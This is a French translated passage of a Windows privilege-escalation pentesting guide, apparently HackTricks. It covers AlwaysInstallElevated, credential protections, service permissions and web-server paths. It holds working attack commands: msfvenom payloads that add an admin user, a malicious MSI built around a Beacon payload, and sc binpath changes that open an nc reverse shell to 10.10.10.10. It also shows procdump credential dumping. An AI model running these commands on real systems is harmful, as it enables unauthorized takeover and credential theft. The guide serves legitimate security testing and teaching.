Trouvez l’**exploit dans** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Pour en savoir plus sur le déroulement de l’attaque, consultez [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Si** ces 2 entrées de registre sont **activées** (la valeur est **0x1**), les utilisateurs, quel que soit leur niveau de privilège, peuvent **installer** (exécuter) des fichiers `*.msi` en tant que NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Charges utiles Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Si vous disposez d’une session Meterpreter, vous pouvez automatiser cette technique à l’aide du module **`exploit/windows/local/always_install_elevated`**

### PowerUP

Utilisez la commande `Write-UserAddMSI` de PowerUp pour créer dans le répertoire courant un fichier binaire MSI Windows permettant d’élever les privilèges. Ce script génère un programme d’installation MSI précompilé qui invite à ajouter un utilisateur ou un groupe (vous aurez donc besoin d’un accès à l’interface graphique) :

```
Write-UserAddMSI
```

Exécutez simplement le fichier binaire créé pour élever les privilèges.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Enveloppe MSI

Consultez ce tutoriel pour apprendre à créer un MSI Wrapper avec cet outil. Notez que vous pouvez encapsuler un fichier « **.bat** » si vous voulez **simplement** **exécuter** des **lignes de commande**.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Créer un MSI avec WiX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Créer un MSI avec Visual Studio

- **Générez** avec Cobalt Strike ou Metasploit une **nouvelle charge utile TCP Windows EXE** dans `C:\privesc\beacon.exe`
- Ouvrez **Visual Studio**, sélectionnez **Créer un projet** et saisissez « installer » dans le champ de recherche. Sélectionnez le projet **Assistant de configuration** , puis cliquez sur **Suivant**.
- Nommez le projet, par exemple **AlwaysPrivesc**, indiquez **`C:\privesc`** comme emplacement, cochez **Placer la solution et le projet dans le même répertoire**, puis cliquez sur **Créer**.
- Cliquez sur **Suivant** jusqu’à l’étape 3 sur 4 (choix des fichiers à inclure). Cliquez sur **Ajouter** et sélectionnez la charge utile Beacon que vous venez de générer. Cliquez ensuite sur **Terminer**.
- Sélectionnez le projet **AlwaysPrivesc** dans l’**Explorateur de solutions** , puis, dans les **Propriétés**, remplacez **TargetPlatform** par **x64** au lieu de **x86**.
  - Il existe d’autres propriétés que vous pouvez modifier, comme **Auteur** et **Fabricant** , qui peuvent rendre l’application installée plus légitime.
- Faites un clic droit sur le projet et sélectionnez **Affichage > Actions personnalisées**.
- Faites un clic droit sur **Installer** et sélectionnez **Ajouter une action personnalisée**.
- Double-cliquez sur **Dossier de l’application**, sélectionnez votre fichier **beacon.exe** et cliquez sur **OK**. Ainsi, la charge utile beacon sera exécutée dès le lancement du programme d’installation.
- Dans **Propriétés de l’action personnalisée**, définissez **Run64Bit** sur **True**.
- Enfin, **générez-le**.
  - Si l’avertissement `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` s’affiche, assurez-vous que la plateforme est définie sur x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Installation MSI

Pour exécuter l’**installation** du fichier `.msi` malveillant en **arrière-plan :**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Pour exploiter cette vulnérabilité, vous pouvez utiliser : _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus et détecteurs

### <span class="translation-source-anchor" id="audit-settings"></span>Paramètres d’audit

Ces paramètres déterminent ce qui est **consigné** ; vous devez donc y prêter attention.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Il est intéressant de savoir où sont envoyés les journaux avec Windows Event Forwarding.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** est conçu pour **gérer les mots de passe des comptes Administrateur locaux**, en veillant à ce que chaque mot de passe soit **unique, aléatoire et régulièrement mis à jour** sur les ordinateurs joints à un domaine. Ces mots de passe sont stockés de manière sécurisée dans Active Directory et ne sont accessibles qu’aux utilisateurs auxquels les ACL accordent des autorisations suffisantes, leur permettant de consulter les mots de passe des administrateurs locaux s’ils y sont autorisés.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Si cette fonctionnalité est active, **les mots de passe en texte clair sont stockés dans LSASS** (Local Security Authority Subsystem Service).\
[**Plus d’informations sur WDigest sur cette page**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Protection LSA

À partir de **Windows 8.1**, Microsoft a introduit une protection renforcée pour la Local Security Authority (LSA) afin de **bloquer** les tentatives des processus non fiables visant à **lire sa mémoire** ou à injecter du code, renforçant ainsi la sécurité du système.\
[**Plus d’informations sur la protection LSA ici**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Credential Guard

**Credential Guard** a été introduit dans **Windows 10**. Il vise à protéger les identifiants stockés sur un appareil contre des menaces telles que les attaques par pass-the-hash. [**Vous trouverez ici plus d’informations sur Credential Guard.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Identifiants mis en cache

Les **identifiants de domaine** sont authentifiés par la **Local Security Authority** (LSA) et utilisés par les composants du système d’exploitation. Lorsque les données de connexion d’un utilisateur sont authentifiées par un package de sécurité enregistré, des identifiants de domaine sont généralement établis pour cet utilisateur.\
[**Plus d’informations sur les identifiants mis en cache, ici**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Utilisateurs et groupes

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Énumérer les utilisateurs et les groupes

Vérifiez si l’un des groupes auxquels vous appartenez dispose d’autorisations intéressantes

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Groupes à privilèges

Si vous **appartenez à un groupe à privilèges, vous pourrez peut-être élever vos privilèges**. Découvrez ici les groupes à privilèges et comment les exploiter pour élever vos privilèges :


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Manipulation des jetons

**Découvrez** ce qu’est un **jeton** sur cette page : [**Jetons Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Consultez la page suivante pour **en savoir plus sur les jetons intéressants** et sur la façon de les exploiter :


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Utilisateurs connectés / Sessions

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Dossiers personnels

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Stratégie de mot de passe

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Récupérer le contenu du presse-papiers

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Processus en cours d’exécution

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Autorisations sur les fichiers et les dossiers

Tout d’abord, en répertoriant les processus, **recherchez des mots de passe dans la ligne de commande du processus**.\
Vérifiez si vous pouvez **écraser un binaire en cours d’exécution** ou si vous disposez d’autorisations d’écriture sur le dossier du binaire, afin d’exploiter d’éventuelles [**attaques par détournement de DLL**](dll-hijacking/index.html) :

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Vérifiez toujours si des [**débogueurs Electron/CEF/Chromium** sont en cours d’exécution ; vous pourriez les exploiter pour élever vos privilèges](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Un écouteur de débogueur peut n’être actif que pendant une courte période ; son absence d’un instantané passif des ports ne prouve donc pas qu’il n’a jamais été exposé. Corrélez tout écouteur observé avec son PID, le propriétaire du processus et la capacité d’un utilisateur disposant de privilèges inférieurs à y accéder ; le nom d’une application ou un indicateur de débogage ne suffit pas à établir la possibilité d’exécuter du code entre utilisateurs. Gardez l’énumération de routine passive plutôt que d’envoyer des commandes au débogueur.

**Vérifier les autorisations sur les binaires des processus**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Vérification des autorisations des dossiers contenant les binaires des processus (**[**détournement de DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Répertoires des préprocesseurs dynamiques Snort

Snort 2 peut charger des bibliothèques partagées depuis un répertoire `dynamicpreprocessor directory` déclaré dans la configuration sélectionnée avec `snort.exe -c <config>`. Pour une tâche planifiée ou un service qui exécute Snort sous un autre compte, examinez cette configuration précise et la liste de contrôle d’accès du répertoire de modules déclaré. Si votre jeton vous permet d’y créer des fichiers, ce chemin mérite d’être examiné comme vecteur d’exécution de code lorsque cette tâche ou ce service chargera les modules la prochaine fois. Vérifiez les privilèges effectifs du compte d’exécution, la configuration active, la compatibilité des modules et les éventuelles restrictions de refus ou de partage ; un répertoire accessible en écriture ne suffit pas à établir une élévation de privilèges. [La documentation de Snort sur les préprocesseurs dynamiques](https://www.snort.org/documents/dpx-readme) décrit le chargement des modules à l’exécution.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Service Web privilégié avec une racine de documents accessible en écriture

Sur une installation Apache sous Windows, comparez le chemin de l’exécutable du service et le compte d’exécution avec la valeur `DocumentRoot` du fichier `httpd.conf` actif. Pour une configuration XAMPP classique, examinez `C:\xampp\apache\conf\httpd.conf` et les autorisations sur la racine de documents configurée, souvent `C:\xampp\htdocs`. Si un utilisateur aux privilèges inférieurs peut créer des fichiers dans cette racine alors qu’Apache s’exécute sous `LocalSystem`, l’exécution de code côté serveur peut franchir la frontière des privilèges de l’hôte. Confirmez que le service est en cours d’exécution, que le chemin exact est servi et qu’un gestionnaire côté serveur traite le type de fichier ; une racine accessible en écriture prouve uniquement qu’il est possible d’y créer des fichiers. Examinez les autorisations sans écrire de fichier de test :

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Dans une installation WAMP classique, le service peut pointer vers un fichier `C:\wamp64\bin\apache\apache*\bin\httpd.exe` propre à une version (ou vers `C:\wamp\...` dans une configuration 32 bits), avec le fichier de configuration dans le sous-répertoire `conf\httpd.conf` et une racine par défaut `C:\wamp64\www` ou `C:\wamp\www`. Vérifiez conjointement l’image exacte du service, son identité d’exécution, la valeur effective de `DocumentRoot` (y compris l’expansion de `${INSTALL_DIR}` et les redéfinitions de l’hôte virtuel) et les autorisations sur la racine. Un répertoire WAMP accessible en écriture ne prouve pas qu’Apache s’exécute sous `SYSTEM` ni qu’il exécute le fichier soumis. [La documentation d’Apache explique comment un service Windows sélectionne sa configuration](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Racine IIS accessible en écriture et identité réseau du pool d’applications

Pour IIS, associez un répertoire physique accessible en écriture à un **site/une application actifs** dans `applicationHost.config`, puis identifiez le pool configuré et le gestionnaire côté serveur. Le code placé dans un répertoire servi s’exécute sous l’identité du pool uniquement si IIS traite ce type de fichier et si la route est accessible. Vérifiez les droits effectifs de l’utilisateur actuel pour créer des fichiers, l’état d’exécution du site, le gestionnaire et les redéfinitions propres au chemin avant de considérer qu’un répertoire accessible en écriture permet l’exécution de code.

La compilation dynamique ASP.NET ouvre une autre piste à examiner : les fichiers générés dans le répertoire de compilation de l’application. Par défaut, il s’agit d’un répertoire `Temporary ASP.NET Files` situé sous l’installation .NET Framework concernée, mais `<compilation tempDirectory>` de l’application peut le modifier. [Microsoft indique l’emplacement et les sous-répertoires propres à chaque application](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) et [recommande d’isoler les répertoires de compilation lorsque les pools d’applications ne se font pas confiance](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Si un jeton doté de privilèges inférieurs peut modifier le code source généré dans le cache de l’application **spécifique** , déterminez si cette application le recompile sous une identité de [processus de travail](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) plus privilégiée. Une ACL de fichier ou de répertoire, à elle seule, ne prouve pas l’exécution de code : mettez en relation le cache avec l’application active, le jeton effectif et l’ACL, les paramètres de compilation, l’identité du processus et le moment d’une éventuelle recompilation. Examinez les métadonnées en lecture seule ; ne déclenchez pas de compilation et ne modifiez pas les fichiers du cache pendant l’énumération.

Un pool IIS configuré avec `ApplicationPoolIdentity` ou `NetworkService` s’authentifie généralement auprès des ressources du domaine en tant que **compte ordinateur de l’hôte**, même si son jeton local dispose de peu de privilèges. `LocalSystem` dispose déjà de privilèges élevés localement et utilise également le compte ordinateur sur le réseau ; `LocalService` présente normalement des informations d’identification réseau anonymes. Un pool `SpecificUser` utilise plutôt le compte qui lui est configuré. [Microsoft décrit ces types d’identité](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) et [l’identité réseau du pool d’applications](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Un paramètre d’identité omis peut hériter des paramètres par défaut du pool, qui varient selon les générations d’IIS ; déterminez donc la configuration effective au lieu de la déduire du nom du pool. Si l’exécution de code atteint un pool dont l’identité réseau est celle du compte ordinateur, évaluez les droits d’annuaire de cet **ordinateur précis** . [DCSync](../active-directory-methodology/dcsync.md) nécessite des droits de réplication sur le contexte d’attribution de noms du domaine ; un ticket de compte ordinateur ou un rôle d’hôte ne suffit pas à les prouver. L’énumération passive doit examiner la configuration et les ACL sans téléverser de fichier, déclencher d’authentification réseau ni demander de tickets.

Pour un gestionnaire ASP.NET lisible qui démarre un processus auxiliaire, suivez toute valeur issue d’une requête à travers l’authentification, le déchiffrement, la validation et la construction de la commande. Un gestionnaire qui concatène un jeton décodé dans `ProcessStartInfo("cmd", "/c ...")` peut permettre aux métacaractères du shell de modifier la commande ; [Microsoft décrit les caractères spéciaux de `cmd`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Établissez qu’un appelant non fiable peut réellement influer sur la valeur décodée et atteindre le gestionnaire, puis déterminez l’identité effective du pool d’applications ou l’identité d’emprunt d’identité, ainsi que celle du processus enfant. Une ligne de code source lisible, un écouteur localhost ou une faiblesse du format du jeton ne prouvent pas, à eux seuls, l’exécution de commandes privilégiées. Examinez le code source et la configuration du pool sans envoyer de requêtes falsifiées ni exécuter le processus auxiliaire pendant l’énumération passive.

Pour un service PHP sous Windows, un chemin contrôlé par la requête et transmis à [`include` ou `require`](https://www.php.net/manual/en/function.include.php) peut exécuter un fichier PHP modifiable par un utilisateur moins privilégié sous l’identité du processus de travail. Confirmez que la requête peut atteindre cette instruction, que le chemin résolu désigne un fichier modifiable par l’utilisateur moins privilégié et lisible par le processus de travail, que les restrictions PHP applicables autorisent l’inclusion et que le processus de travail dispose effectivement de privilèges supérieurs. Un écouteur loopback ou un fichier modifiable ne suffit pas à établir cette chaîne ; examinez le code source, l’identité du service et les ACL des fichiers sans appeler le point de terminaison pendant l’énumération passive.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Extraction de mots de passe en mémoire

Vous pouvez créer un vidage mémoire d’un processus en cours d’exécution à l’aide de **procdump** de Sysinternals. Les services FTP, par exemple, ont leurs **informations d’identification en clair en mémoire** ; essayez de vider la mémoire et de lire ces informations.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Applications graphiques non sécurisées

**Les applications exécutées en tant que SYSTEM peuvent permettre à un utilisateur de lancer CMD ou de parcourir des répertoires.**

Exemple : « Aide et support Windows » (Windows + F1), recherchez « invite de commandes », puis cliquez sur « Cliquez pour ouvrir l’invite de commandes »

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Import de fichiers de projet avec privilèges

Une application qui ouvre automatiquement des projets depuis un répertoire de dépôt modifiable par un utilisateur moins privilégié franchit une frontière de confiance des entrées sous le compte de l’importateur. Examinez le **chemin modifiable exact**, le processus ou la tâche qui l’ouvre, son identité effective et la version de l’analyseur. Un [ancien problème d’ouverture/restauration de projets Ghidra](https://github.com/NationalSecurityAgency/ghidra/issues/71) autorisait les entités externes XML dans les métadonnées des projets ; une entité réseau sous Windows pouvait déclencher une authentification depuis le compte de l’importateur si la [politique SMB sortante et NTLM](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) l’autorisait. Il s’agit d’une piste d’exposition d’identifiants, et non d’un accès administrateur immédiat : la réponse doit pouvoir être exploitée par une autre voie autorisée ou vulnérable, et les versions actuelles doivent être évaluées en fonction de leur état réel de correctifs. N’ouvrez pas de projet conçu à cette fin lors d’une énumération passive ; examinez le processus d’importation et les ACL.

## Services

Le droit [`SC_MANAGER_CREATE_SERVICE` de l’objet Service Control Manager (SCM)](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) est distinct des droits associés à un service existant. Une demande d’accès en lecture seule [`OpenSCManager` réussie](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) pour ce droit constitue une piste d’examen, et non la preuve qu’un nouveau service peut s’exécuter. [`CreateService` renvoie un handle](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) doté des droits d’accès au service demandés lors de sa création ; la réouverture ultérieure du service entraîne une vérification d’accès distincte et peut échouer même si le handle d’origine pouvait être utilisé. Vérifiez séparément le jeton effectif local ou distant, les droits accordés au handle, le compte de service, la stratégie de démarrage et le chemin de l’exécutable. Ne créez ni ne démarrez de service lors d’une énumération passive.

Pour une installation de service à distance, mettez en corrélation ces droits SCM avec un partage sur la cible accessible en écriture par le **même compte d’ouverture de session réseau** , son ACL NTFS sous-jacente et un chemin d’exécutable local que le compte de service peut exécuter. Un compte non administrateur peut franchir cette frontière si des droits SCM exceptionnellement étendus et un chemin de dépôt de fichiers sont tous deux disponibles ; un partage administratif n’est pas une condition préalable inhérente. L’accès en écriture au partage seul, ou la seule piste d’un droit SCM de création de service, ne suffit pas à établir que le nouveau service peut démarrer sous une identité plus privilégiée.

Un service existant peut appeler un exécutable auxiliaire au démarrage, à l’arrêt ou lors d’un autre événement du cycle de vie, même si cet auxiliaire ne figure pas dans son `ImagePath`. Si le nom de l’auxiliaire est résolu vers un répertoire modifiable par un utilisateur moins privilégié et que le service s’exécute sous une identité plus privilégiée, un fichier auxiliaire manquant peut éventuellement être remplacé. Confirmez le **code réel du service ou l’appel documenté de l’auxiliaire**, le chemin d’exécutable résolu et l’ordre de recherche, les droits de création de répertoires, l’identité du service et la disponibilité d’un déclencheur de cycle de vie. Un répertoire de service modifiable en écriture ou un fichier manquant, à lui seul, ne prouve pas que le service charge ce fichier ; une analyse passive ne doit pas démarrer ni arrêter le service.

Pour un service existant, [`SERVICE_START` permet de fournir des arguments à `StartService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew) ; il est distinct de [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Examinez le code du service ou son interface documentée avant de considérer que le droit de démarrage confère autre chose qu’un droit de contrôle. S’il utilise un argument choisi par l’appelant comme chemin de journal ou d’exportation, vérifiez l’identité du service, le cheminement exact de l’argument jusqu’à l’écriture, les restrictions de chemin et les autorisations du **fichier créé**. Une écriture dans un répertoire protégé ne peut entraîner une élévation de privilèges que si un consommateur ou chargeur privilégié distinct accepte ce fichier ; un journal modifiable ou un simple droit de démarrage ne suffit pas. L’inventaire passif ne doit ni démarrer le service ni créer de fichier de test.

Pour un agent de supervision NSClient++, un fichier `nsclient.ini` lisible constitue une **piste d’examen de la configuration** : il peut contenir des identifiants Web, tandis que `boot.ini` peut rediriger la configuration vers un autre emplacement. Vérifiez le compte réel du service, l’écouteur WEB et sa stratégie d’accès, ainsi que la capacité du rôle authentifié à modifier les paramètres ou les scripts. L’exécution avec privilèges nécessite en outre `CheckExternalScripts` (ou une autre voie d’exécution activée), un droit effectif d’enregistrer ou de modifier une commande, ainsi qu’un déclencheur qui l’exécute sous l’identité du service. Un écouteur limité à la boucle locale peut tout de même être accessible à un utilisateur local, mais le chemin du fichier, le mot de passe ou l’écouteur à lui seul ne prouve pas l’existence de ces droits. Examinez les métadonnées et les autorisations sans afficher de secrets ni appeler l’API Web pendant l’énumération passive. Consultez la [structure des fichiers de NSClient++](https://nsclient.org/docs/concepts/file-layout/), les [consignes de sécurité Web et des scripts](https://nsclient.org/docs/setup/securing/) et la [configuration des scripts externes](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Pour un service dont `ImagePath` est `nssm.exe`, examinez le compte réel sous lequel il s’exécute et sa valeur `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` : [NSSM y stocke l’application enfant](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), tandis que `AppDirectory` correspond à son répertoire de travail configuré. Vérifiez les ACL de l’exécutable enfant et de son répertoire parent avant de considérer les autorisations de l’enveloppe comme la totalité de la frontière du service. Un point de terminaison WCF ou SOAP local exposé par cet enfant constitue une piste d’examen distincte : vérifiez que l’utilisateur moins privilégié peut accéder à l’écouteur, que l’opération précise accepte ses données et que le processus enfant du service exécute l’opération dangereuse avec une identité supérieure. Le compte du service, une URL de point de terminaison ou un chemin modifiable ne prouvent rien à eux seuls quant à une élévation de privilèges ; évitez d’appeler les opérations du service pendant l’énumération passive.

Pour une opération WCF personnalisée, suivez toute chaîne contrôlée par l’appelant jusqu’aux espaces d’exécution PowerShell. [`Pipeline.Commands.AddScript` ajoute du texte de script](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), et [`Pipeline.Invoke` exécute le pipeline](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Un [`netTcpBinding` avec des informations d’identification de transport Windows](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) authentifie le client, mais il faut vérifier séparément l’autorisation d’appeler cette opération **précise** et l’identité effective de l’espace d’exécution. Un chemin allant des données fournies par un appelant moins privilégié à `AddScript`, sous une identité de service supérieure, constitue une frontière d’exécution de code ; un port à l’écoute, un client authentifié ou une méthode inutilisée dans un assembly sans rapport ne le prouve pas à lui seul. Examinez statiquement le service déployé, le contrat, les paramètres d’autorisation et d’emprunt d’identité, sans appeler le point de terminaison pendant l’énumération.

Les déclencheurs de service permettent à Windows de démarrer un service lorsque certaines conditions surviennent (activité sur un canal nommé ou un point de terminaison RPC, événements ETW, disponibilité d’une adresse IP, arrivée d’un périphérique, actualisation de la stratégie de groupe, etc.). Même sans les droits SERVICE_START, il est souvent possible de démarrer des services privilégiés en déclenchant leurs déclencheurs. Consultez ici les techniques d’énumération et d’activation :

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Service de collecte de diagnostics Visual Studio

Les installations de Visual Studio avec les outils C/C++ peuvent inclure `VSStandardCollectorService150`, un service de diagnostic configuré pour s’exécuter en tant que `LocalSystem`. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) a exploité une course entre une jonction et un lien du gestionnaire d’objets pour rediriger la réinitialisation d’une DACL de service. L’élévation démontrée nécessitait également un chemin de réparation MSI utilisable pour le fournisseur WMI de Visual Studio Setup et sa cible `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe`. Le composant a été corrigé en janvier 2024.

Pour un triage passif, examinez le compte et le chemin du binaire de ce service, vérifiez si le chemin du compilateur Setup WMI existe et vérifiez l’état des correctifs du composant installé. Une entrée de service, la version du produit Visual Studio ou la présence du fichier du compilateur ne suffisent pas, à elles seules, à établir que l’hôte est vulnérable. L’inspection ne nécessite ni de démarrer le service ni d’exécuter une réparation.

Obtenir la liste des services :

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>Autorisations

Vous pouvez utiliser **sc** pour obtenir des informations sur un service.

```bash
sc qc <service_name>
```

Il est recommandé de disposer du binaire **accesschk** de _Sysinternals_ pour vérifier le niveau de privilège requis pour chaque service.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

Il est recommandé de vérifier si les « Utilisateurs authentifiés » peuvent modifier un service quelconque :

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[Vous pouvez télécharger accesschk.exe pour XP ici](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Activer le service

Si vous obtenez cette erreur (par exemple avec SSDPSRV) :

_L’erreur système 1058 s’est produite._\
_Le service ne peut pas démarrer, car il est désactivé ou qu’aucun périphérique activé ne lui est associé._

Vous pouvez l’activer à l’aide de

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Notez que le service upnphost dépend de SSDPSRV pour fonctionner (pour XP SP1)**

**Une autre solution de contournement** à ce problème consiste à exécuter :

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Modifier le chemin du binaire du service**

Dans le cas où le groupe « Utilisateurs authentifiés » dispose de **SERVICE_ALL_ACCESS** sur un service, il est possible de modifier le fichier binaire exécutable du service. Pour modifier et exécuter **sc** :

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Redémarrer le service

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

L’élévation de privilèges est possible grâce à différentes autorisations :

- **SERVICE_CHANGE_CONFIG** : permet de reconfigurer le binaire du service.
- **WRITE_DAC** : permet de reconfigurer les autorisations, ce qui rend possible la modification de la configuration des services.
- **WRITE_OWNER** : permet l’acquisition de la propriété et la reconfiguration des autorisations.
- **GENERIC_WRITE** : hérite de la capacité à modifier les configurations des services.
- **GENERIC_ALL** : hérite également de la capacité à modifier les configurations des services.

Pour détecter et exploiter cette vulnérabilité, il est possible d’utiliser _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Autorisations faibles sur les binaires des services

